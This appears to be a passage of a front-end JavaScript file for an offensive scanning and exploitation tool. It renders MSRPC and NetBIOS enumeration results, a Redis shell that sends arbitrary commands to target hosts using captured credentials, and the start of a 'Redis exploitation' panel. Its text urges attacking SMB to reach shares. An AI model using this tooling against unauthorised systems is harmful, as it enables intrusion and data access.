// Load Default Config
async function loadConfig() {
  try {
    const response = await fetch(`${API_BASE}/api/settings`);
    const settings = await response.json();

    // Apply LLM settings to form if available
    if (settings.llm_provider && elements.llmProvider) {
      elements.llmProvider.value = settings.llm_provider;
      onProviderChange(); // Update model options based on provider
    }
    if (settings.llm_model && elements.llmModel) {
      elements.llmModel.value = settings.llm_model;
    }
    if (settings.llm_base_url && elements.llmBaseUrl) {
      elements.llmBaseUrl.value = settings.llm_base_url;
    }

    // Apply vision settings
    if (settings.vision_provider && elements.visionProvider) {
      elements.visionProvider.value = settings.vision_provider;
      onVisionProviderChange(); // Update vision model options
    }
    if (settings.vision_model && elements.visionModel) {
      elements.visionModel.value = settings.vision_model;
    }

    // Apply proxy settings
    if (elements.enableProxy) {
      const proxyEnabled = settings.enable_proxy === 'true';
      elements.enableProxy.checked = proxyEnabled;
      if (elements.proxySettings) {
        elements.proxySettings.style.display = proxyEnabled ? 'block' : 'none';
      }
    }
    if (settings.proxy_url && elements.proxyUrl) {
      elements.proxyUrl.value = settings.proxy_url;
    }
  } catch (error) {
    console.error('Failed to load config:', error);
  }
}

// ============ Settings Functions ============

function openSettings() {
  elements.settingsModal.classList.add('active');
}

function closeSettings() {
  elements.settingsModal.classList.remove('active');
}
window.closeSettings = closeSettings;

function toggleApiKeyVisibility() {
  const input = elements.apiKey;
  input.type = input.type === 'password' ? 'text' : 'password';
}
window.toggleApiKeyVisibility = toggleApiKeyVisibility;

async function saveSettings() {
  const apiKey = elements.apiKey.value.trim();
  const provider = elements.llmProvider.value;
  const model = elements.llmModel.value;
  const baseUrl = elements.llmBaseUrl.value.trim();
  const visionProvider = elements.visionProvider ? elements.visionProvider.value : 'qwen';
  const visionModel = elements.visionModel ? elements.visionModel.value : 'qwen-vl-plus';
  const enableProxy = elements.enableProxy ? elements.enableProxy.checked : false;
  const proxyUrl = elements.proxyUrl ? elements.proxyUrl.value.trim() : '';

  // For Ollama, API key is optional
  if (!apiKey && provider !== 'ollama') {
    alert('请输入 API Key');
    return;
  }

  try {
    const response = await fetch(`${API_BASE}/api/settings/apikey`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        qwen_api_key: apiKey || 'ollama',
        llm_provider: provider,
        llm_model: model,
        llm_base_url: baseUrl || null,
        vision_provider: visionProvider,
        vision_model: visionModel,
        enable_proxy: enableProxy,
        proxy_url: enableProxy ? proxyUrl : null
      })
    });

    const result = await response.json();

    if (result.success) {
      addLog('success', '设置已保存');
      apiKeyConfigured = true;
      elements.apiKeyWarning.style.display = 'none';
      elements.startBtn.disabled = false;
      closeSettings();

      // Clear the input for security
      elements.apiKey.value = '';
    } else {
      addLog('error', `保存失败: ${result.detail || result.error}`);
    }
  } catch (error) {
    addLog('error', `保存失败: ${error.message}`);
  }
}
window.saveSettings = saveSettings;

// ============ History Functions ============

async function openHistory() {
  elements.historyModal.classList.add('active');
  await loadHistory();
}
window.openHistory = openHistory;

function closeHistory() {
  elements.historyModal.classList.remove('active');
}
window.closeHistory = closeHistory;

async function loadHistory() {
  try {
    const response = await fetch(`${API_BASE}/api/scans`);
    const scans = await response.json();

    if (scans.length === 0) {
      elements.historyList.innerHTML = '<div class="empty-state">暂无扫描记录</div>';
      return;
    }

    elements.historyList.innerHTML = scans.map(scan => `
      <div class="history-item">
        <div class="history-info">
          <div class="history-target">${escapeHtml(scan.target)}</div>
          <div class="history-meta">
            ${new Date(scan.created_at).toLocaleString()}
            <span class="history-status ${scan.status}">${getStatusText(scan.status)}</span>
          </div>
        </div>
        <div class="history-stats">
          <div class="history-stat">
            <span class="history-stat-value">${scan.pages_scanned || 0}</span>
            <span class="history-stat-label">页面</span>
          </div>
          <div class="history-stat">
            <span class="history-stat-value">${scan.vulnerabilities_found || 0}</span>
            <span class="history-stat-label">漏洞</span>
          </div>
        </div>
        <div class="history-actions">
          ${scan.status === 'stopped' ? `<button class="btn btn-small btn-success" onclick="resumeScanFromHistory(${scan.id})">继续</button>` : ''}
          <button class="btn btn-small" onclick="viewScan(${scan.id})">查看</button>
          <button class="btn btn-small btn-danger" onclick="deleteScan(${scan.id})">删除</button>
        </div>
      </div>
    `).join('');
  } catch (error) {
    elements.historyList.innerHTML = `<div class="empty-state">加载失败: ${error.message}</div>`;
  }
}

async function viewScan(scanId) {
  try {
    const [scanRes, vulnsRes, pagesRes] = await Promise.all([
      fetch(`${API_BASE}/api/scan/${scanId}`),
      fetch(`${API_BASE}/api/scan/${scanId}/vulnerabilities`),
      fetch(`${API_BASE}/api/scan/${scanId}/pages`)
    ]);

    const scan = await scanRes.json();
    const vulns = await vulnsRes.json();
    const pagesList = await pagesRes.json();

    // Close history modal
    closeHistory();

    // Clear current results
    clearResults();

    // Populate with historical data
    elements.target.value = scan.target;

    // Add pages
    pagesList.forEach(page => {
      addPage({
        url: page.url,
        title: page.title,
        linksFound: page.links_count,
        formsFound: page.forms_count
      });
    });

    // Add vulnerabilities
    vulns.forEach(vuln => {
      addVulnerability({
        vulnType: vuln.type,
        severity: vuln.severity,
        location: vuln.location,
        description: vuln.description
      });
    });

    // Update stats
    elements.statPhase.textContent = scan.status === 'completed' ? '✨ 完成' : scan.status;
    elements.statPages.textContent = `${scan.pages_scanned || 0}/${scan.pages_scanned || 0}`;
    elements.statVulns.textContent = scan.vulnerabilities_found || 0;
    elements.progressFill.style.width = '100%';

    addLog('info', `已加载历史扫描: ${scan.target}`);
  } catch (error) {
    addLog('error', `加载失败: ${error.message}`);
  }
}
window.viewScan = viewScan;

async function deleteScan(scanId) {
  if (!confirm('确定要删除这条扫描记录吗？')) return;

  try {
    await fetch(`${API_BASE}/api/scan/${scanId}`, { method: 'DELETE' });
    await loadHistory();
    addLog('info', '扫描记录已删除');
  } catch (error) {
    addLog('error', `删除失败: ${error.message}`);
  }
}
window.deleteScan = deleteScan;

// ============ Resume Functions ============

async function loadResumableScans() {
  const resumableScans = document.getElementById('resumableScans');
  const resumableList = document.getElementById('resumableList');

  if (!resumableScans || !resumableList) return;

  try {
    const response = await fetch(`${API_BASE}/api/scans/resumable`);
    const scans = await response.json();

    // Filter only stopped scans
    const stoppedScans = scans.filter(s => s.status === 'stopped');

    if (stoppedScans.length === 0) {
      resumableScans.style.display = 'none';
      return;
    }

    resumableScans.style.display = 'block';
    resumableList.innerHTML = stoppedScans.map(scan => `
      <div class="resumable-item">
        <div class="resumable-info">
          <div class="resumable-target">${escapeHtml(scan.target)}</div>
          <div class="resumable-meta">
            ${scan.current_phase || 'crawling'} 阶段 · ${scan.pages_scanned || 0} 页已扫描
          </div>
        </div>
        <div class="resumable-actions">
          <button class="btn btn-xs btn-success" onclick="resumeScan(${scan.id})">继续</button>
          <button class="btn btn-xs btn-danger" onclick="deleteScanAndRefresh(${scan.id})">删除</button>
        </div>
      </div>
    `).join('');
  } catch (error) {
    console.error('Failed to load resumable scans:', error);
    resumableScans.style.display = 'none';
  }
}

async function resumeScan(scanId) {
  try {
    addLog('info', `正在恢复扫描 #${scanId}...`);

    const response = await fetch(`${API_BASE}/api/scan/${scanId}/resume`, {
      method: 'POST'
    });

    const result = await response.json();

    if (result.success) {
      currentScanId = scanId;
      isScanning = true;
      updateScanUI(true);
      updateStatus('running', '扫描中');
      addLog('success', `扫描已恢复，从 ${result.resumed_from} 阶段继续，已扫描 ${result.pages_already_scanned} 页`);

      // Hide resumable scans
      document.getElementById('resumableScans').style.display = 'none';
    } else {
      addLog('error', `恢复失败: ${result.detail || result.error}`);
    }
  } catch (error) {
    addLog('error', `恢复失败: ${error.message}`);
  }
}
window.resumeScan = resumeScan;

async function deleteScanAndRefresh(scanId) {
  if (!confirm('确定要删除这条扫描记录吗？')) return;

  try {
    await fetch(`${API_BASE}/api/scan/${scanId}`, { method: 'DELETE' });
    await loadResumableScans();
    addLog('info', '扫描记录已删除');
  } catch (error) {
    addLog('error', `删除失败: ${error.message}`);
  }
}
window.deleteScanAndRefresh = deleteScanAndRefresh;

async function resumeScanFromHistory(scanId) {
  closeHistory();
  await resumeScan(scanId);
}
window.resumeScanFromHistory = resumeScanFromHistory;

function getStatusText(status) {
  const statusMap = {
    'pending': '等待中',
    'running': '运行中',
    'completed': '已完成',
    'stopped': '已停止',
    'failed': '失败',
    'paused': '已暂停'
  };
  return statusMap[status] || status;
}

// Escape HTML
function escapeHtml(text) {
  const div = document.createElement('div');
  div.textContent = text;
  return div.innerHTML;
}

// ============================================
// MSRPC和NetBIOS详细信息查看
// ============================================

// 显示MSRPC详细信息
function showMSRPCDetails() {
  const result = window.lastAttackResult;
  if (!result) {
    alert('无法获取攻击结果');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  
  let endpointsHtml = '';
  if (result.endpoints && result.endpoints.length > 0) {
    endpointsHtml = `
      <div style="margin-top: 20px;">
        <h3 style="color: white; font-size: 16px; margin-bottom: 15px;">🔍 检测到的RPC端点 (${result.endpoints.length}个)</h3>
        <div style="max-height: 400px; overflow-y: auto;">
          ${result.endpoints.map((ep, index) => {
            if (ep.error) {
              return `<div style="padding: 10px; margin-bottom: 10px; background: rgba(239, 68, 68, 0.1); border-radius: 4px; border-left: 3px solid #ef4444;">
                <div style="color: #ef4444; font-size: 12px;">${escapeHtml(ep.error)}</div>
              </div>`;
            }
            return `<div style="padding: 15px; margin-bottom: 10px; background: rgba(168, 85, 247, 0.1); border-radius: 4px; border-left: 3px solid #a855f7;">
              <div style="color: #a855f7; font-weight: bold; margin-bottom: 8px;">端点 ${index + 1}</div>
              <div style="color: #94a3b8; font-size: 12px; font-family: monospace; line-height: 1.6;">
                <div><strong>UUID:</strong> ${escapeHtml(ep.uuid || 'N/A')}</div>
                <div style="margin-top: 5px;"><strong>Binding:</strong> ${escapeHtml(ep.binding || 'N/A')}</div>
                ${ep.annotation ? `<div style="margin-top: 5px;"><strong>注释:</strong> ${escapeHtml(ep.annotation)}</div>` : ''}
              </div>
            </div>`;
          }).join('')}
        </div>
      </div>
    `;
  }

  let attacksHtml = '';
  if (result.potential_attacks && result.potential_attacks.length > 0) {
    attacksHtml = `
      <div style="margin-top: 20px;">
        <h3 style="color: white; font-size: 16px; margin-bottom: 15px;">⚠️ 潜在攻击向量</h3>
        <div style="background: rgba(239, 68, 68, 0.1); border-radius: 4px; padding: 15px;">
          <ul style="margin: 0; padding-left: 20px; color: #ef4444;">
            ${result.potential_attacks.map(attack => `<li style="margin-bottom: 8px;">${escapeHtml(attack)}</li>`).join('')}
          </ul>
        </div>
      </div>
    `;
  }

  let nextStepsHtml = '';
  if (result.next_steps && result.next_steps.length > 0) {
    nextStepsHtml = `
      <div style="margin-top: 20px;">
        <h3 style="color: white; font-size: 16px; margin-bottom: 15px;">💡 下一步建议</h3>
        <div style="background: rgba(59, 130, 246, 0.1); border-radius: 4px; padding: 15px;">
          <ol style="margin: 0; padding-left: 20px; color: #3b82f6;">
            ${result.next_steps.map(step => `<li style="margin-bottom: 8px;">${escapeHtml(step)}</li>`).join('')}
          </ol>
        </div>
      </div>
    `;
  }

  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 900px;">
      <div class="modal-header">
        <h2>🔍 MSRPC详细信息 - ${result.host}:${result.port}</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px; max-height: 70vh; overflow-y: auto;">
        <div style="background: rgba(168, 85, 247, 0.15); border-radius: 8px; padding: 15px; margin-bottom: 20px;">
          <div style="color: #a855f7; font-size: 14px; line-height: 1.8;">
            <div><strong>服务:</strong> Microsoft RPC Endpoint Mapper</div>
            <div><strong>端口:</strong> ${result.port}</div>
            <div><strong>状态:</strong> <span style="color: #22c55e;">✅ 可访问</span></div>
          </div>
        </div>
        
        ${endpointsHtml}
        ${attacksHtml}
        ${nextStepsHtml}
        
        <div style="margin-top: 20px; padding: 15px; background: rgba(251, 191, 36, 0.1); border-radius: 4px; border-left: 3px solid #fbbf24;">
          <div style="color: #fbbf24; font-size: 12px;">
            <strong>💡 说明:</strong> MSRPC (端口135) 是Windows的核心RPC服务，用于远程过程调用。
            通过枚举RPC端点，可以发现系统上运行的服务和潜在的攻击面。
          </div>
        </div>
      </div>
      <div class="form-actions">
        <button class="btn btn-primary" onclick="this.closest('.modal').remove()">关闭</button>
      </div>
    </div>
  `;

  document.body.appendChild(modal);
}
window.showMSRPCDetails = showMSRPCDetails;

// 显示NetBIOS详细信息
function showNetBIOSDetails() {
  const result = window.lastAttackResult;
  if (!result) {
    alert('无法获取攻击结果');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  
  let netbiosNamesHtml = '';
  if (result.netbios_data && result.netbios_data.success && result.netbios_data.names) {
    netbiosNamesHtml = `
      <div style="margin-top: 20px;">
        <h3 style="color: white; font-size: 16px; margin-bottom: 15px;">🏷️ NetBIOS名称 (${result.netbios_data.names.length}个)</h3>
        ${result.netbios_data.workgroup ? `
          <div style="padding: 10px; margin-bottom: 15px; background: rgba(34, 197, 94, 0.15); border-radius: 4px; border-left: 3px solid #22c55e;">
            <div style="color: #22c55e;"><strong>工作组:</strong> ${escapeHtml(result.netbios_data.workgroup)}</div>
          </div>
        ` : ''}
        <div style="max-height: 300px; overflow-y: auto;">
          ${result.netbios_data.names.map((name, index) => `
            <div style="padding: 10px; margin-bottom: 8px; background: rgba(34, 197, 94, 0.1); border-radius: 4px;">
              <div style="color: white; font-family: monospace; font-size: 13px;">
                <strong>${escapeHtml(name.name)}</strong>
              </div>
              <div style="color: #94a3b8; font-size: 11px; margin-top: 5px;">
                Type: ${escapeHtml(name.type)} | Flags: ${escapeHtml(name.flags)}
              </div>
            </div>
          `).join('')}
        </div>
      </div>
    `;
  } else if (result.netbios_data && result.netbios_data.error) {
    netbiosNamesHtml = `
      <div style="margin-top: 20px;">
        <div style="padding: 15px; background: rgba(239, 68, 68, 0.1); border-radius: 4px; border-left: 3px solid #ef4444;">
          <div style="color: #ef4444;">⚠️ NetBIOS查询失败: ${escapeHtml(result.netbios_data.error)}</div>
        </div>
      </div>
    `;
  }

  let sharesHtml = '';
  if (result.shares && Array.isArray(result.shares) && result.shares.length > 0) {
    sharesHtml = `
      <div style="margin-top: 20px;">
        <h3 style="color: white; font-size: 16px; margin-bottom: 15px;">📂 检测到的共享 (${result.shares.length}个)</h3>
        <div style="max-height: 300px; overflow-y: auto;">
          ${result.shares.map(share => {
            const shareName = typeof share === 'string' ? share : share.name;
            const shareComment = typeof share === 'object' ? share.comment : '';
            const shareType = typeof share === 'object' ? share.type : '';
            
            return `<div style="padding: 12px; margin-bottom: 8px; background: rgba(59, 130, 246, 0.1); border-radius: 4px; border-left: 3px solid #3b82f6;">
              <div style="color: white; font-family: monospace; font-size: 13px;">
                <strong>📁 ${escapeHtml(shareName)}</strong>
              </div>
              ${shareComment ? `<div style="color: #94a3b8; font-size: 11px; margin-top: 5px;">${escapeHtml(shareComment)}</div>` : ''}
              ${shareType ? `<div style="color: #94a3b8; font-size: 11px; margin-top: 3px;">Type: ${escapeHtml(shareType)}</div>` : ''}
            </div>`;
          }).join('')}
        </div>
        <div style="margin-top: 15px;">
          <button class="btn btn-primary" onclick="this.closest('.modal').remove(); setTimeout(() => showNetBIOSShares(), 100)">
            📂 查看共享详情
          </button>
        </div>
      </div>
    `;
  } else if (result.shares && result.shares.error) {
    sharesHtml = `
      <div style="margin-top: 20px;">
        <div style="padding: 15px; background: rgba(239, 68, 68, 0.1); border-radius: 4px; border-left: 3px solid #ef4444;">
          <div style="color: #ef4444;">⚠️ 共享枚举失败: ${escapeHtml(result.shares.error)}</div>
          ${result.shares.recommendation ? `<div style="color: #fbbf24; font-size: 11px; margin-top: 8px;">${escapeHtml(result.shares.recommendation)}</div>` : ''}
        </div>
      </div>
    `;
  }

  let attacksHtml = '';
  if (result.potential_attacks && result.potential_attacks.length > 0) {
    attacksHtml = `
      <div style="margin-top: 20px;">
        <h3 style="color: white; font-size: 16px; margin-bottom: 15px;">⚠️ 潜在攻击向量</h3>
        <div style="background: rgba(239, 68, 68, 0.1); border-radius: 4px; padding: 15px;">
          <ul style="margin: 0; padding-left: 20px; color: #ef4444;">
            ${result.potential_attacks.map(attack => `<li style="margin-bottom: 8px;">${escapeHtml(attack)}</li>`).join('')}
          </ul>
        </div>
      </div>
    `;
  }

  let nextStepsHtml = '';
  if (result.next_steps && result.next_steps.length > 0) {
    nextStepsHtml = `
      <div style="margin-top: 20px;">
        <h3 style="color: white; font-size: 16px; margin-bottom: 15px;">💡 下一步建议</h3>
        <div style="background: rgba(59, 130, 246, 0.1); border-radius: 4px; padding: 15px;">
          <ol style="margin: 0; padding-left: 20px; color: #3b82f6;">
            ${result.next_steps.map(step => `<li style="margin-bottom: 8px;">${escapeHtml(step)}</li>`).join('')}
          </ol>
        </div>
      </div>
    `;
  }

  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 900px;">
      <div class="modal-header">
        <h2>🔍 NetBIOS详细信息 - ${result.host}:${result.port}</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px; max-height: 70vh; overflow-y: auto;">
        <div style="background: rgba(34, 197, 94, 0.15); border-radius: 8px; padding: 15px; margin-bottom: 20px;">
          <div style="color: #22c55e; font-size: 14px; line-height: 1.8;">
            <div><strong>服务:</strong> NetBIOS Session Service</div>
            <div><strong>端口:</strong> ${result.port}</div>
            <div><strong>状态:</strong> <span style="color: #22c55e;">✅ 可访问</span></div>
          </div>
        </div>
        
        ${netbiosNamesHtml}
        ${sharesHtml}
        ${attacksHtml}
        ${nextStepsHtml}
        
        <div style="margin-top: 20px; padding: 15px; background: rgba(251, 191, 36, 0.1); border-radius: 4px; border-left: 3px solid #fbbf24;">
          <div style="color: #fbbf24; font-size: 12px;">
            <strong>💡 说明:</strong> NetBIOS (端口139) 是Windows的网络基本输入输出系统，用于局域网内的名称解析和资源共享。
            通过NetBIOS枚举，可以获取主机名、工作组、共享文件夹等信息，为进一步攻击提供情报。
          </div>
        </div>
      </div>
      <div class="form-actions">
        <button class="btn btn-primary" onclick="this.closest('.modal').remove()">关闭</button>
      </div>
    </div>
  `;

  document.body.appendChild(modal);
}
window.showNetBIOSDetails = showNetBIOSDetails;

// 显示NetBIOS共享列表
function showNetBIOSShares() {
  const result = window.lastAttackResult;
  if (!result || !result.shares || !Array.isArray(result.shares) || result.shares.length === 0) {
    alert('没有检测到共享信息');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 800px;">
      <div class="modal-header">
        <h2>📂 NetBIOS共享列表 - ${result.host}</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px;">
        <div style="background: rgba(59, 130, 246, 0.15); border-radius: 8px; padding: 15px; margin-bottom: 20px;">
          <div style="color: #3b82f6; font-size: 14px;">
            检测到 <strong>${result.shares.length}</strong> 个共享文件夹
          </div>
        </div>
        
        <div style="display: grid; gap: 12px; max-height: 500px; overflow-y: auto;">
          ${result.shares.map((share, index) => {
            const shareName = typeof share === 'string' ? share : share.name;
            const shareComment = typeof share === 'object' ? share.comment : '';
            const shareType = typeof share === 'object' ? share.type : '';
            
            // 判断共享类型
            let shareIcon = '📁';
            let shareDesc = '';
            if (shareName.endsWith('$')) {
              shareIcon = '🔒';
              if (shareName === 'C$') shareDesc = ' (系统盘管理共享)';
              else if (shareName === 'ADMIN$') shareDesc = ' (管理共享)';
              else if (shareName === 'IPC$') shareDesc = ' (进程间通信)';
              else shareDesc = ' (隐藏共享)';
            } else if (shareName === 'Users') {
              shareIcon = '👥';
              shareDesc = ' (用户目录)';
            } else if (shareName === 'Public') {
              shareIcon = '🌐';
              shareDesc = ' (公共目录)';
            }
            
            return `<div style="padding: 15px; background: rgba(59, 130, 246, 0.1); border-radius: 8px; border-left: 4px solid #3b82f6;">
              <div style="display: flex; align-items: center; gap: 12px; margin-bottom: 8px;">
                <span style="font-size: 24px;">${shareIcon}</span>
                <div style="flex: 1;">
                  <div style="color: white; font-size: 15px; font-weight: bold; font-family: monospace;">
                    ${escapeHtml(shareName)}${shareDesc}
                  </div>
                  ${shareComment ? `<div style="color: #94a3b8; font-size: 12px; margin-top: 4px;">${escapeHtml(shareComment)}</div>` : ''}
                  ${shareType ? `<div style="color: #94a3b8; font-size: 11px; margin-top: 3px;">Type: ${escapeHtml(shareType)}</div>` : ''}
                </div>
              </div>
              ${shareName !== 'IPC$' ? `
                <div style="margin-top: 10px; padding-top: 10px; border-top: 1px solid rgba(255,255,255,0.1);">
                  <div style="color: #94a3b8; font-size: 11px; margin-bottom: 8px;">
                    💡 可以尝试通过SMB (445端口) 访问此共享
                  </div>
                  <button class="btn btn-small btn-primary" onclick="alert('请先攻击SMB (445端口)，然后使用文件浏览器访问此共享')">
                    📁 访问共享
                  </button>
                </div>
              ` : `
                <div style="margin-top: 10px; padding: 8px; background: rgba(251, 191, 36, 0.1); border-radius: 4px;">
                  <div style="color: #fbbf24; font-size: 11px;">
                    ⚠️ IPC$ 是特殊共享，用于进程间通信，不能浏览文件
                  </div>
                </div>
              `}
            </div>`;
          }).join('')}
        </div>
        
        <div style="margin-top: 20px; padding: 15px; background: rgba(251, 191, 36, 0.1); border-radius: 4px; border-left: 3px solid #fbbf24;">
          <div style="color: #fbbf24; font-size: 12px; line-height: 1.6;">
            <strong>💡 提示:</strong><br>
            • 以 $ 结尾的是隐藏共享，通常需要管理员权限<br>
            • C$ 和 ADMIN$ 需要管理员权限才能访问<br>
            • 普通共享（如Users, Public）可能可以用普通用户访问<br>
            • 要访问这些共享，请攻击SMB (445端口) 并使用文件浏览器
          </div>
        </div>
      </div>
      <div class="form-actions">
        <button class="btn btn-primary" onclick="this.closest('.modal').remove()">关闭</button>
      </div>
    </div>
  `;

  document.body.appendChild(modal);
}
window.showNetBIOSShares = showNetBIOSShares;

// ============================================
// Redis利用工具
// ============================================

// 打开Redis Shell（命令执行界面）
function openRedisShell() {
  const result = window.lastAttackResult;
  const creds = window.lastAttackCredentials;
  
  if (!result || !creds) {
    alert('无法获取Redis连接信息');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 1000px;">
      <div class="modal-header">
        <h2>🖥️ Redis Shell - ${creds.host}:${creds.port}</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px;">
        <!-- Redis信息 -->
        <div style="background: rgba(239, 68, 68, 0.15); border-radius: 8px; padding: 15px; margin-bottom: 20px;">
          <div style="display: grid; grid-template-columns: repeat(3, 1fr); gap: 15px;">
            <div>
              <div style="color: #94a3b8; font-size: 11px;">版本</div>
              <div style="color: white; font-weight: bold;">${result.redis_info?.redis_version || 'Unknown'}</div>
            </div>
            <div>
              <div style="color: #94a3b8; font-size: 11px;">操作系统</div>
              <div style="color: white; font-weight: bold;">${result.redis_info?.os || 'Unknown'}</div>
            </div>
            <div>
              <div style="color: #94a3b8; font-size: 11px;">Keys数量</div>
              <div style="color: white; font-weight: bold;">${result.keys_count || 0}</div>
            </div>
          </div>
        </div>

        <!-- 快捷命令 -->
        <div style="margin-bottom: 15px;">
          <div style="color: #94a3b8; font-size: 12px; margin-bottom: 8px;">快捷命令:</div>
          <div style="display: flex; gap: 8px; flex-wrap: wrap;">
            <button class="btn btn-small btn-secondary" onclick="executeQuickRedisCommand('INFO')">INFO</button>
            <button class="btn btn-small btn-secondary" onclick="executeQuickRedisCommand('KEYS *')">KEYS *</button>
            <button class="btn btn-small btn-secondary" onclick="executeQuickRedisCommand('DBSIZE')">DBSIZE</button>
            <button class="btn btn-small btn-secondary" onclick="executeQuickRedisCommand('CONFIG GET dir')">CONFIG GET dir</button>
            <button class="btn btn-small btn-secondary" onclick="executeQuickRedisCommand('CONFIG GET dbfilename')">CONFIG GET dbfilename</button>
            <button class="btn btn-small btn-secondary" onclick="executeQuickRedisCommand('CONFIG GET requirepass')">CONFIG GET requirepass</button>
          </div>
        </div>

        <!-- 命令输入 -->
        <div style="margin-bottom: 15px;">
          <label style="color: #94a3b8; font-size: 12px; display: block; margin-bottom: 5px;">Redis命令:</label>
          <div style="display: flex; gap: 10px;">
            <input type="text" id="redisCommand" placeholder="输入Redis命令 (如: GET key, SET key value, KEYS *)" 
                   style="flex: 1; background: #0f172a; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px; font-family: monospace;"
                   onkeypress="if(event.key==='Enter') executeRedisCommand()" />
            <button class="btn btn-primary" onclick="executeRedisCommand()">▶️ 执行</button>
            <button class="btn btn-secondary" onclick="clearRedisOutput()">清空</button>
          </div>
          <div style="margin-top: 8px; font-size: 11px; color: #94a3b8;">
            💡 提示: 支持所有Redis命令，如 GET, SET, KEYS, CONFIG, INFO 等
          </div>
        </div>

        <!-- 命令输出 -->
        <div style="background: #0f172a; border-radius: 8px; padding: 15px; min-height: 400px; max-height: 500px; overflow-y: auto; font-family: monospace; font-size: 12px; color: #22c55e;">
          <div id="redisOutput">
            <div style="color: #94a3b8;">Redis Shell 已连接</div>
            <div style="color: #94a3b8;">主机: ${creds.host}:${creds.port}</div>
            <div style="color: #94a3b8;">认证: ${creds.password === '(无密码)' ? '无密码' : '已认证'}</div>
            <div style="color: #94a3b8; margin-top: 10px;">输入命令开始...</div>
          </div>
        </div>

        <!-- 常用命令参考 -->
        <details style="margin-top: 15px;">
          <summary style="cursor: pointer; color: #94a3b8; font-size: 12px;">📖 常用Redis命令参考</summary>
          <div style="margin-top: 10px; padding: 10px; background: rgba(0,0,0,0.2); border-radius: 4px; font-size: 11px; color: #94a3b8;">
            <strong>键值操作:</strong><br>
            • GET key - 获取键值<br>
            • SET key value - 设置键值<br>
            • DEL key - 删除键<br>
            • EXISTS key - 检查键是否存在<br>
            • KEYS pattern - 查找匹配的键<br>
            <br>
            <strong>信息查询:</strong><br>
            • INFO - 服务器信息<br>
            • DBSIZE - 数据库大小<br>
            • CONFIG GET parameter - 获取配置<br>
            • CLIENT LIST - 客户端列表<br>
            <br>
            <strong>配置修改:</strong><br>
            • CONFIG SET parameter value - 设置配置<br>
            • CONFIG GET dir - 获取工作目录<br>
            • CONFIG GET dbfilename - 获取数据库文件名<br>
            <br>
            <strong>持久化:</strong><br>
            • SAVE - 同步保存<br>
            • BGSAVE - 后台保存<br>
          </div>
        </details>
      </div>
    </div>
  `;

  document.body.appendChild(modal);
  
  // 聚焦到命令输入框
  setTimeout(() => {
    document.getElementById('redisCommand').focus();
  }, 100);
}
window.openRedisShell = openRedisShell;

// 执行Redis命令
async function executeRedisCommand() {
  const creds = window.lastAttackCredentials;
  const commandInput = document.getElementById('redisCommand');
  const command = commandInput.value.trim();
  const outputDiv = document.getElementById('redisOutput');
  
  if (!command) {
    return;
  }
  
  // 添加命令到输出
  const commandLine = document.createElement('div');
  commandLine.style.color = '#3b82f6';
  commandLine.style.marginTop = '10px';
  commandLine.textContent = `> ${command}`;
  outputDiv.appendChild(commandLine);
  
  // 显示执行中
  const loadingLine = document.createElement('div');
  loadingLine.style.color = '#fbbf24';
  loadingLine.textContent = '执行中...';
  outputDiv.appendChild(loadingLine);
  
  // 滚动到底部
  outputDiv.scrollTop = outputDiv.scrollHeight;
  
  try {
    const response = await fetch(`${API_BASE}/api/redis-exploit/command`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        password: creds.password === '(无密码)' ? null : creds.password,
        command: command,
        timeout: 10
      })
    });
    
    const result = await response.json();
    
    // 移除"执行中"提示
    loadingLine.remove();
    
    // 添加结果
    const resultLine = document.createElement('div');
    if (result.success) {
      resultLine.style.color = '#22c55e';
      resultLine.style.whiteSpace = 'pre-wrap';
      resultLine.style.wordBreak = 'break-all';
      
      // 格式化输出
      let output = result.result;
      if (typeof output === 'object') {
        output = JSON.stringify(output, null, 2);
      }
      resultLine.textContent = output;
    } else {
      resultLine.style.color = '#ef4444';
      resultLine.textContent = `错误: ${result.error}`;
    }
    outputDiv.appendChild(resultLine);
    
  } catch (error) {
    loadingLine.remove();
    const errorLine = document.createElement('div');
    errorLine.style.color = '#ef4444';
    errorLine.textContent = `错误: ${error.message}`;
    outputDiv.appendChild(errorLine);
  }
  
  // 清空输入框
  commandInput.value = '';
  
  // 滚动到底部
  outputDiv.scrollTop = outputDiv.scrollHeight;
}
window.executeRedisCommand = executeRedisCommand;

// 执行快捷命令
function executeQuickRedisCommand(command) {
  document.getElementById('redisCommand').value = command;
  executeRedisCommand();
}
window.executeQuickRedisCommand = executeQuickRedisCommand;

// 清空Redis输出
function clearRedisOutput() {
  const creds = window.lastAttackCredentials;
  document.getElementById('redisOutput').innerHTML = `
    <div style="color: #94a3b8;">Redis Shell 已连接</div>
    <div style="color: #94a3b8;">主机: ${creds.host}:${creds.port}</div>
    <div style="color: #94a3b8;">认证: ${creds.password === '(无密码)' ? '无密码' : '已认证'}</div>
    <div style="color: #94a3b8; margin-top: 10px;">输入命令开始...</div>
  `;
}
window.clearRedisOutput = clearRedisOutput;

// 打开Redis利用面板
function openRedisExploitPanel() {
  const result = window.lastAttackResult;
  const creds = window.lastAttackCredentials;
  
  if (!result || !creds) {
    alert('无法获取Redis连接信息');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 900px;">
      <div class="modal-header">
        <h2>💀 Redis利用工具 - ${creds.host}:${creds.port}</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px;">
